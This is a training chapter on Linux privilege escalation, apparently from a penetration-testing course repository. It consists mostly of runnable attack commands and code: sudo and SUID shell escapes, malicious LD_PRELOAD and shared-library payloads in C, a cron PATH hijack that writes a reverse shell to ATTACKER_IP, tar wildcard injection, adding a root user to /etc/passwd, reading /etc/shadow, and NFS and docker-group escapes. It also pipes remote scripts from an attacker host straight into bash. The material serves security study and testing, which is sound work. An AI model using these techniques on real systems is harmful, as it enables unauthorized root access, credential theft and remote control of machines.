# 15 — Linux Privilege Escalation

> You have a low-privilege shell. Now what? This section covers every technique to escalate from `www-data` to `root` on a Linux system.

---

## Learning Objectives

- Enumerate a Linux system for privilege escalation vectors
- Exploit SUID/SGID binaries, sudo misconfigurations, and cron jobs
- Abuse capabilities, NFS shares, and kernel vulnerabilities
- Use automated tools (LinPEAS, LinEnum) effectively
- Chain multiple findings for complex escalation paths

---

## 15.1 — Enumeration (Always Start Here)

### Manual Enumeration Checklist

```bash
# === IDENTITY ===
whoami && id
hostname
cat /etc/os-release
uname -a                     # Kernel version — check for kernel exploits

# === SUDO ===
sudo -l                       # ← MOST IMPORTANT COMMAND
# Look for: (ALL) NOPASSWD, specific binaries, env_keep

# === SUID/SGID ===
find / -perm -4000 -type f 2>/dev/null    # SUID
find / -perm -2000 -type f 2>/dev/null    # SGID
# Cross-reference every result with https://gtfobins.github.io/

# === CAPABILITIES ===
getcap -r / 2>/dev/null
# Look for: cap_setuid, cap_setgid, cap_dac_read_search, cap_net_raw

# === CRON JOBS ===
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/
crontab -l
systemctl list-timers --all
# Look for: writable scripts, relative PATH, wildcard usage

# === WRITABLE FILES & DIRECTORIES ===
find / -writable -type f 2>/dev/null | grep -v proc
find / -writable -type d 2>/dev/null

# === INTERESTING FILES ===
find / -name "*.conf" -o -name "*.cfg" -o -name "*.ini" -o -name "*.bak" 2>/dev/null
cat /etc/passwd | grep -v nologin
cat /etc/shadow 2>/dev/null
ls -la /home/*/
find / -name id_rsa 2>/dev/null

# === NETWORK ===
ss -tlnp                     # Internal services not visible externally
cat /etc/hosts
ip route

# === PROCESSES ===
ps auxf
# Look for: processes running as root, custom scripts
```

### Automated Enumeration

```bash
# LinPEAS (best overall)
curl http://ATTACKER_IP/linpeas.sh | bash
# Or download and run:
wget http://ATTACKER_IP/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh

# LinEnum
wget http://ATTACKER_IP/LinEnum.sh && chmod +x LinEnum.sh && ./LinEnum.sh

# linux-smart-enumeration (lse)
wget http://ATTACKER_IP/lse.sh && chmod +x lse.sh && ./lse.sh -l 1

# pspy — monitor processes without root (catches cron jobs)
wget http://ATTACKER_IP/pspy64 && chmod +x pspy64 && ./pspy64
```

---

## 15.2 — Sudo Abuse

### GTFOBins Sudo Exploits

```bash
# Check: sudo -l
# If you see: (root) NOPASSWD: /usr/bin/find
sudo find / -exec /bin/bash \; -quit

# (root) NOPASSWD: /usr/bin/vim
sudo vim -c '!bash'

# (root) NOPASSWD: /usr/bin/python3
sudo python3 -c 'import os; os.system("/bin/bash")'

# (root) NOPASSWD: /usr/bin/less
sudo less /etc/hosts
# Then type: !bash

# (root) NOPASSWD: /usr/bin/awk
sudo awk 'BEGIN {system("/bin/bash")}'

# (root) NOPASSWD: /usr/bin/nmap (older versions)
sudo nmap --interactive
# Then: !bash

# (root) NOPASSWD: /usr/bin/env
sudo env /bin/bash

# (root) NOPASSWD: /usr/bin/perl
sudo perl -e 'exec "/bin/bash";'

# (root) NOPASSWD: /usr/bin/ruby
sudo ruby -e 'exec "/bin/bash"'

# (root) NOPASSWD: /usr/bin/node
sudo node -e 'require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'
```

### Sudo with LD_PRELOAD

```bash
# If sudo -l shows: env_keep += LD_PRELOAD
# Write a malicious shared library:

cat > /tmp/privesc.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
EOF

gcc -fPIC -shared -nostartfiles -o /tmp/privesc.so /tmp/privesc.c
sudo LD_PRELOAD=/tmp/privesc.so /usr/bin/any_allowed_command
```

### Sudo with LD_LIBRARY_PATH

```bash
# If sudo -l shows: env_keep += LD_LIBRARY_PATH
# 1. Check what shared libraries the allowed binary uses:
ldd /usr/bin/allowed_binary

# 2. Create a malicious library with the same name:
cat > /tmp/libfoo.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));
void hijack() {
    unsetenv("LD_LIBRARY_PATH");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
EOF

gcc -fPIC -shared -o /tmp/libfoo.so.6 /tmp/libfoo.c
sudo LD_LIBRARY_PATH=/tmp /usr/bin/allowed_binary
```

---

## 15.3 — SUID/SGID Binary Exploitation

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check every result at: https://gtfobins.github.io/#+suid
```

### Common SUID Exploits

```bash
# /usr/bin/find (SUID)
find / -exec /bin/bash -p \; -quit

# /usr/bin/python3 (SUID)
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# /usr/bin/vim (SUID)
vim -c ':py3 import os; os.setuid(0); os.execl("/bin/bash","bash","-p")'

# /usr/bin/cp (SUID) — overwrite /etc/passwd
# Generate password hash:
openssl passwd -1 "password"
# Create a new passwd entry:
echo 'hacker:$1$hash:0:0:root:/root:/bin/bash' >> /tmp/passwd
cp /tmp/passwd /etc/passwd
su hacker    # password: password

# /usr/bin/base64 (SUID) — read any file
base64 /etc/shadow | base64 -d

# Custom unknown SUID binary
# 1. Run strings on it to understand what it does
strings /usr/local/bin/mystery_binary
# 2. Use strace/ltrace to trace system calls
strace /usr/local/bin/mystery_binary
ltrace /usr/local/bin/mystery_binary
# 3. Look for relative path calls (PATH hijacking opportunity)
```

### SUID Shared Library Injection

```bash
# If an SUID binary loads a shared library from a writable path:
strace /usr/local/bin/suid_binary 2>&1 | grep "open\|access" | grep "No such file"
# Example output: open("/home/user/.config/libcustom.so", ...) = -1 ENOENT

# Create the missing library:
cat > /home/user/.config/libcustom.c << 'EOF'
#include <stdlib.h>
static void init() __attribute__((constructor));
void init() { setuid(0); system("/bin/bash -p"); }
EOF
gcc -fPIC -shared -o /home/user/.config/libcustom.so /home/user/.config/libcustom.c

# Run the SUID binary → get root
/usr/local/bin/suid_binary
```

---

## 15.4 — Cron Job Exploitation

### PATH Hijacking

```bash
# Check /etc/crontab for PATH:
# PATH=/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin

# If a cron job runs a command without absolute path:
# * * * * * root backup.sh

# Create your version earlier in PATH:
echo '#!/bin/bash' > /home/user/backup.sh
echo 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1' >> /home/user/backup.sh
chmod +x /home/user/backup.sh
# Wait for cron to execute your version
```

### Writable Cron Scripts

```bash
# If a root cron job runs a script you can write to:
# * * * * * root /opt/scripts/cleanup.sh
ls -la /opt/scripts/cleanup.sh
# -rwxrwxrwx 1 root root ... ← World-writable!

echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/scripts/cleanup.sh
# Wait for execution
/tmp/rootbash -p    # root shell
```

### Wildcard Injection (tar)

```bash
# If cron runs: tar czf /tmp/backup.tar.gz *
# In the directory where tar runs with wildcard:

echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh privesc.sh"
echo '#!/bin/bash' > privesc.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> privesc.sh
chmod +x privesc.sh

# tar interprets the filenames as command-line flags!
# Wait for cron → /tmp/rootbash -p
```

---

## 15.5 — Linux Capabilities

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null

# cap_setuid+ep on python3
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_setuid+ep on perl
/usr/bin/perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'

# cap_dac_read_search on a binary — read any file
# (e.g., on tar) — can read /etc/shadow
/usr/bin/tar czf /tmp/shadow.tar.gz /etc/shadow
tar xzf /tmp/shadow.tar.gz
cat etc/shadow

# cap_net_raw — can sniff network traffic
```

---

## 15.6 — NFS no_root_squash

```bash
# On target: check NFS exports
cat /etc/exports
# /shared *(rw,no_root_squash)     ← vulnerable!

# On attacker: mount the share as root
sudo mount -t nfs target_ip:/shared /mnt/nfs
sudo cp /bin/bash /mnt/nfs/rootbash
sudo chmod +s /mnt/nfs/rootbash

# On target:
/shared/rootbash -p    # root shell
```

---

## 15.7 — Kernel Exploits

```bash
# Identify kernel version
uname -r
cat /etc/os-release

# Search for exploits
searchsploit linux kernel $(uname -r | cut -d'-' -f1) privilege escalation

# Common kernel exploits:
# DirtyPipe (CVE-2022-0847) — Linux 5.8 to 5.16.11
# DirtyCow (CVE-2016-5195) — Linux 2.6.22 to 4.8.3
# PwnKit (CVE-2021-4034)   — Polkit pkexec (almost universal)

# Use linux-exploit-suggester:
wget http://ATTACKER_IP/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh && ./linux-exploit-suggester.sh
```

> **⚠️ OSCP Note:** Kernel exploits should be your **last resort**. They can crash the target. Try all other methods first.

---

## 15.8 — Writable /etc/passwd

```bash
# If /etc/passwd is writable:
ls -la /etc/passwd
# -rw-rw-rw- 1 root root ... ← writable!

# Generate a password hash
openssl passwd -1 "hacked"
# $1$xyz$abc...

# Add a root user
echo 'hacker:$1$xyz$abc...:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
# Password: hacked → root shell
```

---

## 15.9 — Docker Group Privilege Escalation

```bash
# If current user is in the docker group:
id
# uid=1000(user) gid=1000(user) groups=1000(user),999(docker)

# Mount the host filesystem into a container
docker run -v /:/mnt --rm -it alpine chroot /mnt bash
# You now have root access to the entire host filesystem
```

---

## Privilege Escalation Decision Tree

```mermaid
flowchart TD
    Start[Low-privilege shell] --> Sudo{sudo -l?}
    Sudo -->|Allowed commands| GTFOBins[Check GTFOBins]
    Sudo -->|env_keep LD_PRELOAD| LDP[LD_PRELOAD exploit]
    Sudo -->|Nothing useful| SUID{SUID binaries?}
    SUID -->|Found| GTFOBins2[Check GTFOBins +suid]
    SUID -->|Nothing useful| Cron{Cron jobs?}
    Cron -->|Writable script| CronExploit[Inject into script]
    Cron -->|PATH hijack| PathHijack[Create binary in PATH]
    Cron -->|Wildcard| WildcardInject[Wildcard injection]
    Cron -->|Nothing| Caps{Capabilities?}
    Caps -->|cap_setuid| CapExploit[Setuid exploit]
    Caps -->|Nothing| NFS{NFS no_root_squash?}
    NFS -->|Yes| NFSExploit[Mount + SUID bash]
    NFS -->|No| Docker{Docker group?}
    Docker -->|Yes| DockerExploit[Mount host fs]
    Docker -->|No| Kernel[Kernel exploit — last resort]
    
    style Start fill:#3498db,color:#fff
    style GTFOBins fill:#27ae60,color:#fff
    style GTFOBins2 fill:#27ae60,color:#fff
    style Kernel fill:#e74c3c,color:#fff
```

---

## Examples

| File | Description |
|------|-------------|
| [linux-privesc-checklist.md](examples/linux-privesc-checklist.md) | Step-by-step enumeration and exploitation checklist |

---

**Next → [16 - Windows Privilege Escalation](../16-windows-privilege-escalation/README.md)**
